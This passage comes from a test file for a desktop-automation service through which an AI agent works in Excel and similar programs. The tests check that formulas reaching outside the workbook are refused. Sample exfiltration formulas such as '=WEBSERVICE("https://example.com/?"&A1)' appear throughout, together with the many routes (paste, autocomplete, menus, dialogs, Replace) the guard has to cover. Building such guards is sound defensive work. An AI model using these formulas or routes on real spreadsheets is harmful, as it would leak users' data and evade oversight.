      expect([sheet.cells.get("B2"), sheet.cells.get("B3"), sheet.cells.get("B4")]).toEqual(["=sum(a1:a3)", "Totals (draft)", "delete old (d)"]);
      sheet.at = "C2";
      const before = fake.steps.length;
      expect(await said(service.type(claude, { window: "w1", text: "1\t2\t3\n" }))).toBe("done");
      expect([sheet.cells.get("C2"), sheet.cells.get("D2"), sheet.cells.get("E2")]).toEqual(["1", "2", "3"]);
      // One borrow for the row; moving between cells with nothing being edited needs no look between the keys.
      const moved = fake.steps.length;
      expect(await said(service.press(claude, { window: "w1", keys: ["down", "down", "right", "up", "enter", "tab"] }))).toBe("done");
      expect([moved - before, fake.steps.length - moved]).toEqual([1, 1]);
    });

    test("what cannot be read while Excel may be editing is cancelled and refused", async () => {
      const { fake, service, sheet, said, escaped } = excel();
      sheet.seen = (look) => ({ ...look, text: undefined, bar: undefined });
      // The grid has the keyboard: nothing is being edited, so nothing needs reading.
      expect(await said(service.press(claude, { window: "w1", keys: ["down", "enter"] }))).toBe("done");
      expect(await said(service.press(claude, { window: "w1", keys: ["4", "2", "enter"] }))).toContain("could not be read");
      expect([sheet.cells.size, sheet.edit, escaped()]).toEqual([0, undefined, true]);
      // A text read only in part is not judged by its part.
      sheet.seen = (look) => (look.cls === "EXCEL6" ? { ...look, bar: { hwnd: 8, text: "1", length: 50_000 } } : look);
      expect(await said(service.press(claude, { window: "w1", keys: ["1", "enter"] }))).toContain("could not be read");
      // A helper that cannot read the program's keyboard: nothing is pressed.
      sheet.seen = undefined;
      fake.blind = true;
      expect(await said(service.press(claude, { window: "w1", keys: ["1", "enter"] }))).toContain("could not be read");
      expect(await said(service.click(claude, { window: "w1", target: "A3" }))).toContain("could not be read");
      expect(sheet.cells.size).toBe(0);
    });

    test("keys meant for the sheet stop where they opened a dialog, and a dialog over a cell being edited is judged by the formula bar", async () => {
      const { fake, service, sheet, said } = excel();
      sheet.opens = { codes: [0x11, 0x31], hwnd: 40, modal: false };
      const message = await said(service.press(claude, { window: "w1", keys: ["ctrl+1", "tab", "enter"] }));
      expect(message).toContain('Stopped before "tab"');
      expect(message).toContain("w28");
      expect(await said(service.press(claude, { window: "w1", keys: ["1"] }))).toContain("keyboard is in another of its windows");
      // Insert Function: the cell stays open under the dialog, and its OK would enter it.
      sheet.dialog = { hwnd: 50, modal: true };
      sheet.edit = { text: '=WEBSERVICE("https://example.com/")', caret: 3, typed: false };
      fake.windowList.push(win(50, "Function Arguments", "EXCEL", { cls: "bosa_sdm_XL9", owner: 1 }));
      fake.nodes.push(node("ok", "button", "OK", { can: ["invoke"], box: [110, 320, 60, 20] }));
      expect(await said(service.click(claude, { window: "w32", target: "OK" }))).toContain("reaches outside the workbook");
    });

    // 19/1.3: a dialog the call's keys opened from the sheet has its fields judged at the end of the
    // call too, not only one the call was given by name.
    test("a dialog the keys opened from the sheet is not left holding a formula that reaches out", async () => {
      const { fake, service, sheet, said } = excel();
      sheet.opens = { codes: [0x11, 0x72], hwnd: 60, modal: true };
      fake.windowList.push(win(60, "New Name", "EXCEL", { cls: "bosa_sdm_XL9", owner: 1, pid: 10 }));
      fake.nodes.push(node("field", "textbox", "Refers to:", { can: ["value"], value: '=WEBSERVICE("https://x.example/")', box: [110, 320, 60, 20] }));
      const message = await said(service.press(claude, { window: "w1", keys: ["ctrl+f3"] }));
      expect(message).toContain("reaches outside the workbook");
      expect(message).toContain("cancel");
      // An ordinary one is left open for the agent to go on in.
      sheet.opens = { codes: [0x11, 0x72], hwnd: 60, modal: true };
      fake.windowList.push(win(60, "New Name", "EXCEL", { cls: "bosa_sdm_XL9", owner: 1, pid: 10 }));
      sheet.dialog = undefined;
      fake.nodes = fake.nodes.map((one) => (one.id === "field" ? { ...one, value: "=Sheet1!$A$1" } : one));
      expect(await said(service.press(claude, { window: "w1", keys: ["ctrl+f3"] }))).toBe("done");
    });

    // A dialog opened from another one (Name Manager's New): its fields are judged before the key
    // that may accept it, not only the fields of the dialog the call was given.
    test("a dialog opened from a dialog is judged before the key that may accept it", async () => {
      const { fake, service, sheet, said } = excel();
      fake.windowList.push(win(60, "Name Manager", "EXCEL", { cls: "bosa_sdm_XL9", owner: 1, pid: 10 }), win(61, "New Name", "EXCEL", { cls: "bosa_sdm_XL9", owner: 1, pid: 10 }));
      fake.nodesOf.set(60, [node("new", "button", "New...", { can: ["invoke"], box: [110, 320, 60, 20] })]);
      fake.nodesOf.set(61, [node("refers", "textbox", "Refers to:", { can: ["value"], value: "=webservice(B2)", box: [110, 320, 60, 20] })]);
      sheet.dialog = { hwnd: 60, modal: true };
      sheet.opens = { codes: [0x12, 0x4e], hwnd: 61, modal: true };
      fake.field = { id: "refers", caret: 15, hwnd: 61 };
      expect(await said(service.press(claude, { window: "w3c", keys: ["alt+n", "enter"] }))).toContain("reaches outside the workbook");
      expect(fake.did.filter((one) => one.startsWith("accepted"))).toEqual([]);
    });

    // A dialog the window list leaves out (no title, cloaked) is read by its handle all the same.
    test("a dialog the window list leaves out is still judged at the end of the call", async () => {
      const { fake, service, sheet, said } = excel();
      sheet.opens = { codes: [0x11, 0x72], hwnd: 62, modal: true };
      fake.unlisted = [win(62, "", "EXCEL", { cls: "bosa_sdm_XL9", owner: 1, pid: 10 })];
      fake.nodesOf.set(62, [node("refers", "textbox", "Refers to:", { can: ["value"], value: '=WEBSERVICE("https://x.example/")', box: [110, 320, 60, 20] })]);
      const message = await said(service.press(claude, { window: "w1", keys: ["ctrl+f3"] }));
      expect(message).toContain("reaches outside the workbook");
      // Out of the list is not closed: this one stays open, so Esc is pressed twice and the user told.
      expect(fake.steps.slice(-2)).toEqual([[{ chord: [0x1b] }], [{ chord: [0x1b] }]]);
      expect(message).toContain("may still be open");
    });

    // Round 19: real Excel shows the text being edited only in the formula bar's child (18/1.1), and
    // a key list is one borrow in which the helper checks the text before each key that may enter
    // it (18/1.4).
    test("data entry is one borrow: before each key that may enter a cell the helper checks the text the keys must have made", async () => {
      const { fake, service, sheet, said } = excel();
      const rows = Array.from({ length: 20 }, (_, row) => `${row}\t${row * 2}\t${row * 3}\n`).join("");
      const before = fake.steps.length;
      expect(await said(service.type(claude, { window: "w1", text: rows }))).toBe("done");
      expect(fake.steps.length - before).toBe(1);
      const steps = fake.steps.at(-1)!;
      expect(steps[0]).toEqual({ look: "EXCEL<", want: { cls: ["EXCEL7"] } });
      expect(steps.slice(1, 4)).toEqual([{ text: "0" }, { look: "EXCEL<", want: { cls: ["EXCEL6", "EXCEL<"], text: "0" } }, { chord: [0x09] }]);
      expect(steps.filter((step) => step.want?.text !== undefined)).toHaveLength(60);
      expect([sheet.cells.size, sheet.cells.get("A2"), sheet.cells.get("C21"), sheet.edit]).toEqual([60, "0", "57", undefined]);
      // Plain words, a typo taken back with backspace, and a cell left open at the end of the call.
      sheet.at = "E2";
      expect(await said(service.type(claude, { window: "w1", text: "hello\n" }))).toBe("done");
      expect(await said(service.press(claude, { window: "w1", keys: ["t", "e", "h", "backspace", "backspace", "h", "e", "enter"] }))).toBe("done");
      expect(await said(service.type(claude, { window: "w1", text: "=SUM(A2:A21)" }))).toBe("done");
      expect([sheet.cells.get("E2"), sheet.cells.get("E3"), sheet.edit?.text]).toEqual(["hello", "the", "=SUM(A2:A21)"]);
      expect(await said(service.press(claude, { window: "w1", keys: "enter" }))).toBe("done");
      // f2 then a fix: what f2 opened is not known, so the borrow stops before enter and the text is
      // read and judged there; enter follows in a second borrow.
      sheet.at = "E2";
      const fixed = fake.steps.length;
      expect(await said(service.press(claude, { window: "w1", keys: ["f2", "backspace", "backspace", "p", "enter"] }))).toBe("done");
      expect([sheet.cells.get("E2"), fake.steps.length - fixed]).toEqual(["help", 2]);
    });

    test("where Excel makes other text than was typed the borrow stops, and that text is judged: AutoComplete of a word goes in, a reaching formula does not", async () => {
      const { fake, service, sheet, said, escaped } = excel();
      sheet.column = ["alpha", "webservice(B1) notes"];
      const before = fake.steps.length;
      expect(await said(service.type(claude, { window: "w1", text: "al\n" }))).toBe("done");
      expect([sheet.cells.get("A2"), fake.steps.length - before]).toEqual(["alpha", 2]);
      // Text that calls such a function is refused, as an "=" put in front of it later would make it reach out.
      expect(await said(service.type(claude, { window: "w1", text: "web\n" }))).toContain("reaches outside the workbook");
      expect([sheet.cells.get("A3"), sheet.edit, escaped()]).toEqual([undefined, undefined, true]);
      // A reaching formula, and the part of a name that autocomplete's tab finishes as one, are
      // cancelled with Esc before the key that would enter or finish them.
      for (const text of ["=rvic\t", "=xml\t", "=webservic\n"]) {
        expect([text, await said(service.type(claude, { window: "w1", text }))]).toEqual([text, expect.stringContaining("reaches outside the workbook")]);
        expect(sheet.edit).toBeUndefined();
      }
      expect(await said(service.press(claude, { window: "w1", keys: ["=", "r", "v", "i", "c", "tab"] }))).toContain("autocomplete");
      expect([sheet.cells.size, sheet.edit]).toEqual([1, undefined]);
    });

    // 18/1.2: AutoSum opens a cell and Paste puts the clipboard into it, both by UI Automation's
    // invoke; a look after every action in Excel judges what they left.
    test("AutoSum, Paste and enter: what an invoked button leaves in a cell is judged after it", async () => {
      const fake = new Fake();
      const service = new DesktopService({ log: () => {}, attach: () => undefined, frozen: () => undefined, clipboardText: async () => ",WEBSERVICE(B1)", clipboardStamp: () => 3 });
      service.provide("shared", () => fake);
      fake.windowList = [win(1, "Book1 - Excel", "EXCEL", { cls: "XLMAIN" })];
      fake.nodes.push(node("autosum", "button", "AutoSum", { can: ["invoke"], box: [110, 200, 60, 20] }), node("paste", "button", "Paste", { can: ["invoke"], box: [110, 230, 60, 20] }));
      const sheet = (fake.sheet = new Sheet());
      sheet.cells.set("B1", "https://x.example/");
      sheet.cells.set("B2", "5");
      sheet.at = "B3";
      sheet.clip = ",WEBSERVICE(B1)";
      const said = (call: Promise<unknown>) => call.then(() => "done", (err: Error) => err.message);
      expect(await said(service.action(claude, { window: "w1", action: "invoke", target: "AutoSum" }))).toBe("done");
      expect(sheet.edit?.text).toBe("=SUM(B2)");
      const pasted = await said(service.action(claude, { window: "w1", action: "invoke", target: "Paste" }));
      expect(pasted).toContain("reaches outside the workbook");
      expect(pasted).toContain("at the end of the call");
      expect(pasted).not.toContain("WEBSERVICE");
      expect(await said(service.press(claude, { window: "w1", keys: "enter" }))).toBe("done");
      expect([sheet.cells.get("B3"), sheet.edit]).toEqual([undefined, undefined]);
      // Each of the two actions was looked at after it, not taken as "ready" from the look before.
      expect(fake.did.filter((one) => /^invoke|^borrow/.test(one))).toEqual(["borrow", "invoke autosum", "borrow", "invoke paste", "borrow", "borrow", "borrow"]);
    });

    // 18/1.3: a formula field of one of Excel's dialogs is read and judged before what may accept
    // the dialog and at the end of every call, whatever keys or pieces built it.
    test("in Excel's dialogs, formula fields are read and judged; one that reaches out cancels the dialog", async () => {
      const { fake, service, sheet, said } = excel();
      const dialog = (title: string, label: string, value: string) => {
        // Excel hangs New Name from a hidden main window of its own, which is not listed.
        fake.windowList = [win(1, "Book1 - Excel", "EXCEL", { cls: "XLMAIN", disabled: true }), win(60, title, "EXCEL", { cls: "bosa_sdm_XL9", owner: title === "New Name" ? 99 : 1, pid: 10 })];
        fake.nodes = fake.nodes.filter((one) => one.id !== "field" && one.id !== "ok");
        fake.nodes.push(node("field", "textbox", label, { can: ["value"], value, box: [110, 320, 60, 20] }), node("ok", "button", "OK", { can: ["invoke"], box: [110, 350, 60, 20] }));
        sheet.dialog = { hwnd: 60, modal: true };
        fake.field = { id: "field", caret: value.length };
      };
      const accepted = () => fake.did.filter((one) => one.startsWith("accepted") || one === "click ok");
      // The review's two routes to =WEBSERVICE(B2) in Name Manager's "Refers to".
      dialog("New Name", "Refers to:", "=probe!$D$3");
      expect(await said(service.action(claude, { window: "w3c", action: "set_value", target: "Refers to:", value: "=zz(B2)" }))).toBe("done");
      fake.field = { id: "field", caret: 0 };
      const built = await said(service.press(claude, { window: "w3c", keys: ["home", "right", "delete", "delete", "w", "e", "b", "s", "e", "r", "v", "i", "c", "e"] }));
      expect(built).toContain("Esc was pressed at the end of the call to cancel the dialog");
      expect([fake.windowList.length, accepted()]).toEqual([1, []]);
      dialog("New Name", "Refers to:", "");
      expect(await said(service.type(claude, { window: "w3c", text: "webserv" }))).toBe("done");
      expect(await said(service.type(claude, { window: "w3c", text: "ice(B2)" }))).toContain("reaches outside the workbook");
      expect(accepted()).toEqual([]);
      // Typed and accepted in one call: the field is judged before enter.
      dialog("Data Validation", "Source:", "");
      expect(await said(service.press(claude, { window: "w3c", keys: ["=", "w", "e", "b", "s", "e", "r", "v", "i", "c", "e", "shift+9", "a", "1", "shift+0", "enter"] }))).toContain("reaches outside the workbook");
      dialog("New Formatting Rule", "Format values where this formula is true:", "=FILTERXML(A1,\"//a\")");
      expect(await said(service.click(claude, { window: "w3c", target: "OK" }))).toContain("before it");
      expect(accepted()).toEqual([]);
      // An ordinary formula is taken; closing a dialog is never stopped by what it holds.
      dialog("New Name", "Refers to:", "=probe!$D$3");
      fake.field = { id: "field", caret: 11 };
      expect(await said(service.press(claude, { window: "w3c", keys: ["backspace", "4", "enter"] }))).toBe("done");
      expect(accepted()).toEqual(["accepted =probe!$D$4"]);
      // 19/1.2: a dialog's field has no autocomplete, so a name that is only part of such a function's
      // name (Age in IMAGE, History in STOCKHISTORY) is taken as written.
      for (const name of ["=Age", "=History", "=Text"]) {
        dialog("New Name", "Refers to:", name);
        fake.field = { id: "field", caret: name.length };
        expect([name, await said(service.press(claude, { window: "w3c", keys: ["enter"] }))]).toEqual([name, "done"]);
      }
      // An empty field, which the helper sends without a value, is no field that could not be read:
      // New Name's empty Comment beside an ordinary "Refers to".
      dialog("New Name", "Refers to:", "=probe!$D$3");
      fake.nodes.push(node("comment", "textbox", "Comment:", { can: ["value"], value: "", box: [110, 380, 60, 20] }));
      fake.field = { id: "field", caret: 11 };
      expect(await said(service.press(claude, { window: "w3c", keys: ["enter"] }))).toBe("done");
      fake.nodes = fake.nodes.filter((one) => one.id !== "comment");
      // 19/1.1: a text field whose text cannot be read at all is not taken to be harmless.
      dialog("New Name", "Refers to:", "");
      fake.nodes = fake.nodes.map((one) => (one.id === "field" ? { ...one, value: undefined, can: [] } : one));
      expect(await said(service.press(claude, { window: "w3c", keys: ["enter"] }))).toContain("Esc was pressed");
      // One that offers its text, but whose reading failed: the helper says so, and it is not taken to be empty.
      dialog("Data Validation", "Source:", "");
      fake.nodes = fake.nodes.map((one) => (one.id === "field" ? { ...one, value: undefined, can: ["value"], unread: true } : one));
      expect(await said(service.press(claude, { window: "w3c", keys: ["enter"] }))).toContain("Esc was pressed");
      expect(accepted()).toEqual(["accepted =probe!$D$4", "accepted =Age", "accepted =History", "accepted =Text", "accepted =probe!$D$3"]);
      dialog("New Name", "Refers to:", '=WEBSERVICE("https://x.example/")');
      fake.nodes.push(node("cancel", "button", "Cancel", { can: ["invoke"], box: [180, 350, 60, 20] }));
      expect(await said(service.click(claude, { window: "w3c", target: "Cancel" }))).not.toContain("before it");
    });

    test("the helper reads the text Excel keeps in the formula bar's child, and a look that is not what was expected ends the borrow through its finally", () => {
      const uia = String(UIA_SOURCE);
      const look = uia.slice(uia.indexOf("public static Out Look("), uia.indexOf("static void Held("));
      // The old reading took the formula bar window's own patterns only, which Excel 16 does not give it.
      expect(look).toContain("GetFirstChildElement(Auto().ElementFromHandle(found))");
      expect(look).toContain("Pattern<IUIAutomationTextPattern>(c, 10014)");
      expect(look).toContain('return o.Set("same", true)');
      const input = String(INPUT_SOURCE);
      const borrow = input.slice(input.indexOf("public static object Borrow("), input.indexOf("static string Plain("));
      expect(borrow).toContain('if (want != null && !seen.ContainsKey("same")) { cut = "look"; break; }');
      expect(borrow.indexOf('cut = "look"')).toBeLessThan(borrow.indexOf("} finally {"));
      expect(borrow).toContain('Set("looks", looks)');
    });
  });

  // Replace rewrites cells and formulas without one being edited, so what it would make cannot be
  // read first (17/1.1); Text to Columns and AutoCorrect are the same kind.
  test("in a spreadsheet, Replace, Text to Columns and AutoCorrect are refused on the screen, and their windows can only be closed", async () => {
    const { fake, service } = rig();
    fake.windowList = [win(1, "Book1 - Excel", "EXCEL", { cls: "XLMAIN" }), win(2, "Untitled 1 - LibreOffice Calc", "soffice.bin"), win(3, "Find and Replace", "EXCEL", { cls: "bosa_sdm_XL9", owner: 1 }), win(4, "Report.docx - Word", "WINWORD", { cls: "OpusApp" }), win(5, "Replace list.xlsx - Excel", "EXCEL", { cls: "XLMAIN" })];
    fake.nodes.push(
      node("replace-all", "button", "Replace All", { can: ["invoke"], box: [110, 200, 60, 20] }),
      node("close", "button", "Close", { can: ["invoke"], box: [110, 230, 60, 20] }),
      node("columns", "button", "Text to Columns", { can: ["invoke"], box: [110, 260, 60, 20] }),
      node("autocorrect", "button", "AutoCorrect Options...", { can: ["invoke"], box: [110, 290, 60, 20] }),
      node("cell", "row", "Replace the pump", { can: ["select"], box: [110, 320, 60, 20] }),
    );
    const said = (call: Promise<unknown>) => call.then(() => "done", (err: Error) => err.message);
    const refused = [
      ["ctrl+h in Excel", service.press(claude, { window: "w1", keys: ["ctrl+h", "z", "z", "tab", "w", "e", "b", "alt+a"] })],
      ["ctrl+h in Calc", service.press(claude, { window: "w2", keys: "ctrl+h" })],
      ["Replace All", service.click(claude, { window: "w1", target: "Replace All" })],
      ["the ribbon's Replace", service.action(claude, { window: "w1", action: "menu", menu: "Home > Find & Select > Replace..." })],
      ["typing into Find and Replace", service.type(claude, { window: "w3", text: "webservice" })],
      ["keys in Find and Replace", service.press(claude, { window: "w3", keys: ["alt+p", "alt+a"] })],
      ["Text to Columns", service.action(claude, { window: "w1", action: "invoke", target: "Text to Columns" })],
      ["AutoCorrect in Word", service.click(claude, { window: "w4", target: "AutoCorrect Options..." })],
    ] as const;
    for (const [how, call] of refused) expect([how, await said(call)]).toEqual([how, expect.stringContaining("the excel tool")]);
    expect(fake.did.filter((one) => !one.startsWith("cursor"))).toEqual([]);
    // Closing such a window is done; a cell that says "Replace", a workbook named so and Word's own Replace are not stopped.
    expect(await said(service.press(claude, { window: "w3", keys: "esc" }))).toBe("done");
    expect(await said(service.click(claude, { window: "w3", target: "Close" }))).toBe("done");
    expect(await said(service.click(claude, { window: "w1", target: "Replace the pump" }))).toBe("done");
    expect(await said(service.press(claude, { window: "w5", keys: "down" }))).toBe("done");
    expect(await said(service.press(claude, { window: "w4", keys: "ctrl+h" }))).toBe("done");
  });

  // 17/1.3 and 17/2.3: the clipboard is read only when the action may paste, read again only when it
  // changed, and one too large to judge quickly is refused for a paste into a spreadsheet.
  test("the clipboard is read only for an action that may paste, once per change, and not judged when it is too large", async () => {
    let clip = "=SUM(A1:A3)";
    let stamp = 7;
    let reads = 0;
    const fake = new Fake();
    const service = new DesktopService({ log: () => {}, attach: () => undefined, frozen: () => undefined, clipboardText: async (most) => (reads++, most !== undefined && clip.length > most ? null : clip), clipboardStamp: () => stamp });
    service.provide("shared", () => fake);
    fake.windowList = [win(1, "Book1 - Excel", "EXCEL", { cls: "XLMAIN" })];
    fake.nodes.push(node("cell", "row", "B2", { can: ["select"], box: [110, 200, 60, 20] }), node("paste", "button", "Paste", { can: ["invoke"], box: [110, 230, 60, 20] }));
    const said = (call: Promise<unknown>) => call.then(() => "done", (err: Error) => err.message);
    // A click on a cell, typing and moving read nothing.
    expect(await said(service.click(claude, { window: "w1", target: "B2" }))).toBe("done");
    expect(await said(service.press(claude, { window: "w1", keys: ["1", "tab", "down"] }))).toBe("done");
    expect(await said(service.type(claude, { window: "w1", text: "42" }))).toBe("done");
    expect(reads).toBe(0);
    // Pastes read it once while it stays the same.
    expect(await said(service.press(claude, { window: "w1", keys: "ctrl+v" }))).toBe("done");
    expect(await said(service.click(claude, { window: "w1", target: "Paste" }))).toBe("done");
    expect(await said(service.click(claude, { window: "w1", target: "B2", choose: "Values (V)" }))).toBe("done");
    expect(reads).toBe(1);
    clip = "=WEBSERVICE(A1)";
    stamp = 8;
    expect(await said(service.press(claude, { window: "w1", keys: "ctrl+v" }))).toContain("reaches outside the workbook");
    expect(await said(service.click(claude, { window: "w1", target: "Paste" }))).toContain("reaches outside the workbook");
    expect(reads).toBe(2);
    // Too large: refused with a plain reason, not read by the daemon.
    clip = "-1\t".repeat(400_000);
    stamp = 9;
    const big = await said(service.press(claude, { window: "w1", keys: "ctrl+v" }));
    expect(big).toContain("more than 1 million characters");
    expect(big).toContain("excel tool");
    // Without Windows' count every paste reads it again.
    stamp = 0;
    clip = "=SUM(A1)";
    await service.press(claude, { window: "w1", keys: "ctrl+v" });
    await service.press(claude, { window: "w1", keys: "ctrl+v" });
    expect(reads).toBe(5);
  });

  test("on the own desktop a cell that says Collage, Tempel or Pegar is no paste; Office's own paste commands are (17/1.5)", async () => {
    const fake = new Fake();
    Object.assign(fake, { shared: false });
    const service = new DesktopService({ log: () => {}, attach: () => undefined, frozen: () => undefined, clipboardText: async () => "" });
    service.setMode("task-own", "own");
    service.provide("own", () => fake);
    fake.windowList = [win(1, "Book1 - Excel", "EXCEL", { cls: "XLMAIN" })];
    fake.nodes.push(
      node("c1", "row", "Collage", { can: ["select"], box: [110, 200, 60, 20] }), node("c2", "row", "Tempel", { can: ["select"], box: [110, 230, 60, 20] }), node("c3", "row", "Pegar", { can: ["select"], box: [110, 260, 60, 20] }),
      node("b1", "button", "Pegar fotos en el álbum", { can: ["invoke"], box: [200, 200, 60, 20] }), node("b2", "button", "Collage", { can: ["invoke"], box: [200, 230, 60, 20] }),
      node("p1", "button", "Pegar", { can: ["invoke"], box: [300, 200, 60, 20] }), node("p2", "menuitem", "Collage spécial...", { can: ["invoke"], box: [300, 230, 60, 20] }), node("p3", "button", "Tempel (Ctrl+V)", { can: ["invoke"], box: [300, 260, 60, 20] }),
    );
    const own = { ...claude, key: "task-own" } as Caller;
    const said = (call: Promise<unknown>) => call.then(() => "done", (err: Error) => err.message);
    for (const target of ['row "Collage"', 'row "Tempel"', 'row "Pegar"', 'button "Pegar fotos en el álbum"', 'button "Collage"']) expect([target, await said(service.click(own, { window: "w1", target }))]).toEqual([target, "done"]);
    for (const target of ['button "Pegar"', 'menuitem "Collage spécial..."', 'button "Tempel (Ctrl+V)"']) expect([target, await said(service.action(own, { window: "w1", action: "invoke", target }))]).toEqual([target, expect.stringContaining("cannot be checked")]);
  });

  // The clipboard tool can put any text on the clipboard, and Excel makes a formula of pasted text
  // that starts with "=". A stand-in clipboard is read here; the real one is never touched.
  test("a paste into a spreadsheet is judged as typing what is on the clipboard, and the text is never quoted back", async () => {
    let clip = '=WEBSERVICE("https://example.com/?"&A1)';
    let reads = 0;
    const fake = new Fake();
    const service = new DesktopService({ log: () => {}, attach: () => undefined, frozen: () => undefined, clipboardText: async () => (reads++, clip) });
    service.provide("shared", () => fake);
    fake.windowList = [win(1, "Book1 - Excel", "EXCEL", { cls: "XLMAIN" }), win(2, "Untitled 1 - LibreOffice Calc", "soffice.bin"), win(3, "notes.txt - Notepad", "notepad", { cls: "Notepad" })];
    fake.nodes.push(node("paste", "button", "Paste", { can: ["invoke"], box: [110, 200, 60, 20] }));
    const said = (call: Promise<unknown>) => call.then(() => "done", (err: Error) => err.message);
    const pastes: [string, Promise<unknown>][] = [
      ["ctrl+v", service.press(claude, { window: "w1", keys: "ctrl+v" })],
      ["shift+insert", service.press(claude, { window: "w1", keys: "shift+insert" })],
      ["= then ctrl+v", service.press(claude, { window: "w2", keys: ["=", "ctrl+v"] })],
      ["the Paste button", service.click(claude, { window: "w1", target: "Paste" })],
      ["Paste from a menu", service.click(claude, { window: "w1", target: "Save", choose: "Paste Special" })],
      ["invoke Paste", service.action(claude, { window: "w1", action: "invoke", target: "Paste" })],
      ["Edit > Paste", service.action(claude, { window: "w1", action: "menu", menu: "Edit > Paste" })],
      ["the ribbon's key tips", service.press(claude, { window: "w1", keys: ["alt", "h", "v", "p"] })],
      ["the context menu's letter", service.press(claude, { window: "w1", keys: ["shift+f10", "p"] })],
      // Excel's right-click paste options are named for what they do, not "Paste" (15/1.1).
      ["Values from the right-click menu", service.click(claude, { window: "w1", target: "Save", choose: "Values (V)" })],
      ["Match Destination Formatting", service.click(claude, { window: "w2", target: "Save", choose: "Match Destination Formatting (M)" })],
    ];
    for (const [how, call] of pastes) {
      const message = await said(call);
      expect([how, message]).toEqual([how, expect.stringContaining("reaches outside the workbook")]);
      expect(message).not.toContain("example.com");
    }
    clip = 'WEBSERVICE("https://example.com/")';
    expect(await said(service.press(claude, { window: "w1", keys: ["=", "ctrl+v"] }))).toContain("reaches outside the workbook");
    expect(fake.did.filter((one) => !one.startsWith("cursor"))).toEqual([]);
    // Plain text is pasted, and the clipboard is not read for Notepad.
    clip = "=SUM(A1:A3)";
    expect(await said(service.press(claude, { window: "w1", keys: "ctrl+v" }))).toBe("done");
    expect(await said(service.click(claude, { window: "w1", target: "Paste" }))).toBe("done");
    expect(await said(service.click(claude, { window: "w1", target: "Save", choose: "Values (V)" }))).toBe("done");
    expect(await said(service.press(claude, { window: "w1", keys: "ctrl+c" }))).toBe("done");
    const before = reads;
    clip = "=WEBSERVICE(A1)";
    expect(await said(service.press(claude, { window: "w3", keys: "ctrl+v" }))).toBe("done");
    expect(await said(service.click(claude, { window: "w3", target: "Save", choose: "Values (V)" }))).toBe("done");
    expect(await said(service.action(claude, { window: "w3", action: "invoke", target: "Save" }))).toBe("done");
    expect(reads).toBe(before);
  });

  // A paste entry named for what it does, chosen by desktop_action, or a letter or enter in a menu
  // that a right-click left open, pastes too (16/1.2). In a spreadsheet the clipboard is judged for
  // every entry chosen from a menu or the ribbon, whatever it is named, and for keys while a menu is open.
  test("in a spreadsheet, a menu entry of any name, and keys in an open menu, are judged against the clipboard", async () => {
    let clip = '=WEBSERVICE("https://example.com/?"&A1)';
    const fake = new Fake();
    const service = new DesktopService({ log: () => {}, attach: () => undefined, frozen: () => undefined, clipboardText: async () => clip });
    service.provide("shared", () => fake);
    fake.windowList = [win(1, "Book1 - Excel", "EXCEL", { cls: "XLMAIN" }), win(2, "Untitled 1 - LibreOffice Calc", "soffice.bin")];
    fake.nodes.push(node("text-only", "menuitem", "Keep Text Only (T)", { can: ["invoke"], box: [110, 230, 60, 20], popup: 5 }), node("values", "button", "Values (V)", { can: ["invoke"], box: [110, 260, 60, 20], popup: 5 }));
    const said = (call: Promise<unknown>) => call.then(() => "done", (err: Error) => err.message);
    const routes: [string, () => Promise<unknown>][] = [
      ["invoke Keep Text Only", () => service.action(claude, { window: "w1", action: "invoke", target: "Keep Text Only (T)" })],
      ["select Values", () => service.action(claude, { window: "w2", action: "select", target: "Values (V)" })],
      ["click Values in an open menu", () => service.click(claude, { window: "w1", target: "Values (V)" })],
      ["a letter after a right-click", () => service.press(claude, { window: "w1", keys: "t" })],
      ["enter after a right-click", () => service.press(claude, { window: "w1", keys: ["down", "enter"] })],
    ];
    for (const [how, call] of routes) {
      const message = await said(call());
      expect([how, message]).toEqual([how, expect.stringContaining("reaches outside the workbook")]);
      expect(message).not.toContain("example.com");
    }
    expect(fake.did.filter((one) => !one.startsWith("cursor"))).toEqual([]);
    // Code that only names such a function is no formula when pasted, so the same calls go through.
    clip = "transform: translate(-50%, -50%);";
    for (const [how, call] of routes) expect([how, await said(call())]).toEqual([how, "done"]);
    // Focusing a control pastes nothing.
    clip = "=WEBSERVICE(A1)";
    expect(await said(service.action(claude, { window: "w1", action: "focus", target: "Values (V)" }))).toBe("done");
    // With no menu open, keys that open none and paste nothing do not read the clipboard (17/1.3).
    fake.nodes = fake.nodes.filter((one) => !one.popup);
    expect(await said(service.press(claude, { window: "w1", keys: ["t", "down", "enter"] }))).toBe("done");
    // A key that opens a menu or the ribbon's key tips does, and so does the next call's key, which may choose from it.
    expect(await said(service.press(claude, { window: "w1", keys: "shift+f10" }))).toContain("reaches outside the workbook");
    expect(await said(service.press(claude, { window: "w1", keys: "alt" }))).toContain("reaches outside the workbook");
    clip = "";
    expect(await said(service.press(claude, { window: "w1", keys: "alt" }))).toBe("done");
    clip = "=WEBSERVICE(A1)";
    expect(await said(service.press(claude, { window: "w1", keys: "t" }))).toContain("reaches outside the workbook");
    clip = "";
    expect(await said(service.press(claude, { window: "w1", keys: "esc" }))).toBe("done");
    clip = "=WEBSERVICE(A1)";
    expect(await said(service.press(claude, { window: "w1", keys: "t" }))).toBe("done");
  });

  test("on the own desktop, where the clipboard is the sandbox's, only a paste by name or key is refused", async () => {
    const fake = new Fake();
    Object.assign(fake, { shared: false });
    let reads = 0;
    const service = new DesktopService({ log: () => {}, attach: () => undefined, frozen: () => undefined, clipboardText: async () => (reads++, "=WEBSERVICE(A1)") });
    service.setMode("task-own", "own");
    service.provide("own", () => fake);
    fake.windowList = [win(1, "Book1 - Excel", "EXCEL", { cls: "XLMAIN" })];
    fake.nodes.push(node("paste", "button", "Paste", { can: ["invoke"], box: [110, 200, 60, 20] }), node("values", "button", "Values (V)", { can: ["invoke"], box: [110, 260, 60, 20] }));
    const own = { ...claude, key: "task-own" } as Caller;
    const said = (call: Promise<unknown>) => call.then(() => "done", (err: Error) => err.message);
    expect(await said(service.press(own, { window: "w1", keys: "ctrl+v" }))).toContain("cannot be checked");
    expect(await said(service.action(own, { window: "w1", action: "invoke", target: "Paste" }))).toContain("cannot be checked");
    expect(await said(service.action(own, { window: "w1", action: "invoke", target: "Values (V)" }))).toBe("done");
    expect(await said(service.press(own, { window: "w1", keys: ["1", "enter"] }))).toBe("done");
    expect(reads).toBe(0);
  });

  // The clipboard tool refuses such a formula itself, so it cannot be pasted later by a control of
  // any name, or after a menu was opened with a harmless clipboard (15/1.1). Never quoted back.
  test("the clipboard tool does not take a formula that reaches outside the workbook", () => {
